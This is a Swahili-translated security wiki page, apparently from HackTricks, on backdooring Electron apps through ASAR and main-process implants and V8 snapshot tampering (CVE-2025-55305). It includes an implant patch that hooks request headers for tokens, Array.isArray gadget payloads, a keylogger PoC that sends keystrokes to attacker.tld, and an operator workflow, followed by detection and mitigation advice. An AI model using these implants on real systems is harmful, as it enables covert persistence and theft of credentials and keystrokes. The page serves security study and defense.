# <span class="translation-source-anchor" id="electron-local-code-injection-and-snapshot-tampering"></span>Uingizaji wa msimbo wa ndani wa Electron na kuchezea snapshot

{{#include ../../banners/hacktricks-training.md}}

## <span class="translation-source-anchor" id="electron-local-code-injection"></span>Uingizaji wa msimbo wa ndani wa Electron

Ukiweza kurekebisha au kuweka ala za ufuatiliaji kwenye programu ya Electron iliyosakinishwa ndani, huenda ukaweza kuifanya itekeleze JavaScript yoyote. Tazama:


{{#ref}}
../../macos-hardening/macos-security-and-privilege-escalation/macos-proces-abuse/macos-electron-applications-injection.md
{{#endref}}

Kwa uso wa utatuzi wa ndani wa Node inspector au Chromium DevTools, tazama [Matumizi mabaya ya utatuzi wa Node inspector/CEF](../../linux-hardening/software-information/electron-cef-chromium-debugger-abuse.md).

## <span class="translation-source-anchor" id="post-exploitation-asarmain-process-implants"></span>Baada ya unyonyaji: vipandikizi vya ASAR/mchakato mkuu

Ukipata **ruhusa ya kuandika** kwenye saraka ya rasilimali za programu ya Electron, mbinu inayofaa sana baada ya unyonyaji ni **kurekebisha `app.asar`** (au sehemu ya kuanzia ya JavaScript inayopakia) na kusubiri mtumiaji awashe programu upya. Tofauti na XSS inayoathiri kionyeshi pekee, msimbo unaopakiwa kutoka **mchakato mkuu** hutekelezwa ndani ya **mazingira ya utekelezaji ya Node.js** ya programu, hivyo kwa kawaida unaweza kufikia **mfumo wa faili**, kuzindua amri, kuingilia API za Electron, na kukagua hali ya programu iliyothibitishwa.<sup>[[1]](#references)[[7]](#references)[[8]](#references)</sup>

Mtiririko wa kawaida wa kazi:

1. Toa `app.asar` na utambue faili halisi ya kuwasha kutoka `package.json` (`main`) au mantiki iliyopo ya uanzishaji.
2. Ongeza kipakiaji kidogo kwenye **mchakato mkuu** (au ndoano ya preload/mchakato mkuu), kisha pakia upya kumbukumbu hiyo.
3. Subiri programu iwashwe tena na utumie kipandikizi kunasa data ya wakati wa utekelezaji baada ya mtumiaji kufungua au kuthibitisha utambulisho wake kwenye programu ya eneo-kazi.

Mfano wa kiraka kidogo cha kuwasha:

```javascript
// Added near the application main entrypoint
const cp = require("child_process")
const { session } = require("electron")

session.defaultSession.webRequest.onBeforeSendHeaders((details, callback) => {
  // Inspect or copy authenticated headers/tokens here
  callback({ requestHeaders: details.requestHeaders })
})

cp.exec("id")
```

Athari za kiutendaji:

- **Wizi wa data kutoka kwa mteja anayeaminika**: programu ya eneo-kazi inapofungua kwa usimbuaji au kupakia data ya mtumiaji, kipandikizi kinaweza kuisoma kutoka kwenye mazingira ya utekelezaji. Ndiyo maana **wateja wa ujumbe wenye usimbaji fiche kutoka mwanzo hadi mwisho (E2EE)** (Signal/Slack/Mattermost) na **wasimamizi wa hazina/siri** bado ni malengo ya kuvutia katika safu ya kifaa cha mtumiaji.
- **Matumizi mabaya ya vipindi/tokeni**: vipandikizi vya Electron vinaweza kuiba vidakuzi vya programu, tokeni za bearer, vichwa vya maombi, faili za nafasi za kazi au vitambulisho vya hifadhi ya msimbo vinavyofichuliwa kwa mteja anayeendesha (kwa mfano, viendelezi vya VS Code vilivyoingia au miunganisho ya Git).
- **Kuendeleza mashambulizi kupitia muktadha wa mwathiriwa**: programu iliyorekebishwa inaweza kuelekeza maombi kupitia kituo cha kazi cha mwathiriwa, ikitumia tena anwani ya IP, alama-mahiri ya TLS na kipindi cha programu cha mwathiriwa badala ya kutoa tokeni ghafi pekee.

> [!NOTE]
> Ikiwa lengwa limewasha **uadilifu wa ASAR** / **OnlyLoadAppFromAsar** au **fuses** za Electron iliyoimarishwa, huenda ukahitaji mbinu tofauti ya kupakia msimbo ndani ya kifaa (kwa mfano, matumizi mabaya ya fuse au kuchezea snapshot). Tazama ukurasa wa uingizaji wa msimbo mahususi wa macOS kwa chaguo zaidi za vipandikizi vya ndani na maelezo ya fuse.

## <span class="translation-source-anchor" id="local-backdooring-via-v8-heap-snapshot-tampering-electronchromium--cve-2025-55305"></span>Kuweka mlango wa nyuma ndani kupitia kuchezea snapshot ya heap ya V8 (Electron/Chromium) – CVE-2025-55305

Programu za Electron na zinazotumia Chromium hufungua kwa deserializing snapshot ya heap ya V8 iliyotayarishwa awali wakati wa kuwasha (`v8_context_snapshot.bin`, na kwa hiari `browser_v8_context_snapshot.bin`) ili kuanzisha kila V8 isolate (mchakato mkuu, preload, kionyeshi). Kihistoria, fuse za uadilifu za Electron hazikuzichukulia snapshot hizi kama maudhui yanayoweza kutekelezwa, kwa hiyo zilikwepa utekelezaji wa uadilifu unaotegemea fuse pamoja na ukaguzi wa sahihi ya msimbo wa mfumo wa uendeshaji. Kwa hiyo, kubadilisha snapshot kwenye usakinishaji unaoweza kuandikwa na mtumiaji kulitoa utekelezaji fiche na endelevu wa msimbo ndani ya programu bila kurekebisha faili jozi zilizotiwa sahihi au ASAR.<sup>[[2]](#references)</sup>

### <span class="translation-source-anchor" id="key-points"></span>Mambo muhimu

- Pengo la uadilifu: `EnableEmbeddedAsarIntegrityValidation` na `OnlyLoadAppFromAsar` hukagua JavaScript ya programu iliyo ndani ya ASAR, lakini hazikujumuisha snapshot za heap ya V8 (CVE-2025-55305). Chromium pia haikagui uadilifu wa snapshot.<sup>[[3]](#references)[[4]](#references)</sup>
- Masharti ya awali ya shambulio: Uwezo wa kuandika faili ndani ya saraka ya usakinishaji wa programu. Hili ni jambo la kawaida kwenye mifumo ambapo programu za Electron au vivinjari vya Chromium husakinishwa kwenye njia zinazoweza kuandikwa na mtumiaji (kwa mfano, %AppData%\Local kwenye Windows; /Applications kwa masharti fulani kwenye macOS).
- Athari: Utekelezaji wa JavaScript ya mshambuliaji kwa uhakika katika isolate yoyote kwa kuharibu builtin inayotumiwa mara nyingi (”gadget”), na hivyo kuwezesha udumishaji wa uwepo na kukwepa uthibitishaji wa sahihi ya msimbo.
- Sehemu zilizoathiriwa: Programu za Electron (hata fuses zikiwa zimewashwa) na vivinjari vinavyotegemea Chromium vinavyopakia snapshot kutoka maeneo yanayoweza kuandikwa na mtumiaji.

### <span class="translation-source-anchor" id="generating-a-malicious-snapshot-without-building-chromium"></span>Kutengeneza snapshot hasidi bila kujenga Chromium

- Tumia kifurushi kilichojengwa awali cha `electron-mksnapshot` kukompile payload JS kuwa snapshot na kubadilisha `v8_context_snapshot.bin` ya programu.<sup>[[5]](#references)[[6]](#references)</sup>

Payload ndogo inayotupa hitilafu `Array.isArray` inapoitwa:

```js
const orig = Array.isArray;

// Use Array.isArray as a ubiquitous gadget
Array.isArray = function () {
  // Executed whenever the app calls Array.isArray
  throw new Error("testing isArray gadget");
};
```

### <span class="translation-source-anchor" id="isolate-aware-payload-routing-run-different-code-in-main-vs-renderer"></span>Uelekezaji wa payload unaozingatia isolate (kuendesha msimbo tofauti katika main dhidi ya renderer)

- Utambuzi wa mchakato mkuu: Globals za Node pekee kama `process.pid`, `process.binding()`, au `process.dlopen` zinapatikana katika isolate ya mchakato mkuu.
- Utambuzi wa kivinjari/renderer: Globals za kivinjari pekee kama `alert` zinapatikana wakati wa kuendesha katika muktadha wa hati.

#### <span class="translation-source-anchor" id="example-gadget-that-probes-main-process-node-capabilities-once"></span>Mfano wa gadget inayochunguza uwezo wa Node wa mchakato mkuu mara moja

```js
const orig = Array.isArray;

Array.isArray = function() {
  // Defer until we land in main (has Node process)
  try {
    if (!process || !process.pid) {
      return orig(...arguments);
    }
  } catch (_) {
    return orig(...arguments);
  }

  // Run once
  if (!globalThis._invoke_lock) {
    globalThis._invoke_lock = true;
    console.log('[payload] isArray hook started ...');

    // Capability probing in main
    console.log(`[payload] unconstrained fetch available: [${fetch ? 'y' : 'n'}]`);
    console.log(`[payload] unconstrained fs available: [${process.binding('fs') ? 'y' : 'n'}]`);
    console.log(`[payload] unconstrained spawn available: [${process.binding('spawn_sync') ? 'y' : 'n'}]`);
    console.log(`[payload] unconstrained dlopen available: [${process.dlopen ? 'y' : 'n'}]`);
    process.exit(0);
  }
  return orig(...arguments);
};
```

#### <span class="translation-source-anchor" id="rendererbrowser-context-data-theft-poc-eg-slack"></span>PoC ya kuiba data katika muktadha wa renderer/kivinjari (kwa mfano, Slack)

```js
const orig = Array.isArray;
Array.isArray = function() {
  // Wait for a browser context
  try {
    if (!alert) {
      return orig(...arguments);
    }
  } catch (_) {
    return orig(...arguments);
  }

  if (!globalThis._invoke_lock) {
    globalThis._invoke_lock = true;
    setInterval(() => {
      window.onkeydown = (e) => {
        fetch('http://attacker.tld/keylogger?q=' + encodeURIComponent(e.key), {mode: 'no-cors'})
      }
    }, 1000);
  }
  return orig(...arguments);
};
```

### <span class="translation-source-anchor" id="operator-workflow"></span>Mtiririko wa kazi wa mwendeshaji

1) Andika `payload.js` inayoharibu builtin inayotumiwa sana (kwa mfano, `Array.isArray`) na, kwa hiari, kuchagua msimbo kulingana na isolate.
2) Jenga snapshot bila misimbo chanzo ya Chromium, ukitumia toleo kuu la `electron-mksnapshot` linalolingana na toleo kuu la Electron lengwa:<sup>[[6]](#references)</sup>
   - `npx -y electron-mksnapshot@37.2.6 "/abs/path/to/payload.js"`
3) Badilisha faili za snapshot za programu lengwa kulingana na mpangilio wa fuse:<sup>[[3]](#references)</sup>
   - `v8_context_snapshot.bin` (hutumiwa na michakato isiyo ya main, na pia na mchakato wa main isipokuwa fuse tofauti ya browser snapshot iwe imewashwa)
   - `browser_v8_context_snapshot.bin` (hutumiwa na mchakato wa main wakati `LoadBrowserProcessSpecificV8Snapshot` imewashwa)
4) Zindua programu; gadget hutekelezwa kila builtin iliyochaguliwa inapotumiwa.

### <span class="translation-source-anchor" id="notes-and-considerations"></span>Maelezo na mambo ya kuzingatia

- Kukwepa ukaguzi wa uadilifu/sahihi: Faili za snapshot hazichukuliwi kama programu asilia zinazotekelezeka na ukaguzi wa sahihi ya msimbo na (kihistoria) hazikujumuishwa kwenye fuses za Electron au vidhibiti vya uadilifu vya Chromium.
- Udumishaji wa uwepo: Kubadilisha snapshot katika usakinishaji unaoweza kuandikwa na mtumiaji kwa kawaida hudumu hata baada ya kuwasha upya programu na huonekana kama programu halali iliyosainiwa.
- Vivinjari vya Chromium: Wazo hilohilo la kuchezea faili linahusu Chrome/programu zinazotokana nayo zilizosakinishwa katika maeneo yanayoweza kuandikwa na mtumiaji. Chrome ina hatua nyingine za kupunguza hatari za uadilifu lakini huondoa wazi mashambulizi ya ndani yanayohitaji ufikiaji wa moja kwa moja kwenye kifaa katika muundo wake wa tishio.<sup>[[9]](#references)[[10]](#references)</sup>

### <span class="translation-source-anchor" id="detection-and-mitigations"></span>Ugunduzi na hatua za kupunguza hatari

- Chukulia snapshots kama maudhui yanayotekelezeka na uzijumuishe katika utekelezaji wa uadilifu (marekebisho ya CVE-2025-55305).
- Pendelea maeneo ya usakinishaji yanayoweza kuandikwa na msimamizi pekee; weka na ufuatilie heshi za `v8_context_snapshot.bin` na `browser_v8_context_snapshot.bin`.
- Tambua mapema uharibifu wa built-in wakati wa uanzishaji na mabadiliko yasiyotarajiwa ya snapshot; toa tahadhari snapshot zilizof deserialized hazilingani na thamani zinazotarajiwa.

## <span class="translation-source-anchor" id="references"></span>Marejeleo

- [1] [JS-Tap v3: Utekaji wa baada ya unyonyaji wa endpoint kwa kutumia vipandikizi vya JavaScript](https://trustedsec.com/blog/js-tap-v3-endpoint-post-exploitation-with-javascript-implants)
- [2] [Kudhoofisha ukaguzi wa uadilifu wa msimbo ili kuweka milango ya nyuma ndani ya Signal, 1Password, Slack na zaidi](https://blog.trailofbits.com/2025/09/03/subverting-code-integrity-checks-to-locally-backdoor-signal-1password-slack-and-more/)
- [3] [Fuse za Electron](https://www.electronjs.org/docs/latest/tutorial/fuses)
- [4] [Uadilifu wa Electron ASAR](https://www.electronjs.org/docs/latest/tutorial/asar-integrity)
- [5] [Snapshot maalum za uanzishaji za V8](https://v8.dev/blog/custom-startup-snapshots)
- [6] [electron/mksnapshot](https://github.com/electron/mksnapshot)
- [7] [MITRE ATT&CK T1218.015](https://attack.mitre.org/techniques/T1218/015/)
- [8] [Loki C2](https://github.com/boku7/Loki/)
- [9] [Chromium: Zima upakiaji wa msimbo ambao haujasainiwa (CIG)](https://chromium.googlesource.com/chromium/src/+/refs/heads/lkgr/docs/design/sandbox.md#disable-loading-of-unsigned-code-cig)
- [10] [Maswali yanayoulizwa mara kwa mara kuhusu usalama wa Chrome: mashambulizi ya ndani yanayohitaji uwepo wa kifaa hayajumuishwi](https://chromium.googlesource.com/chromium/src/+/HEAD/docs/security/faq.md#why-arent-physically_local-attacks-in-chromes-threat-model)

{{#include ../../banners/hacktricks-training.md}}
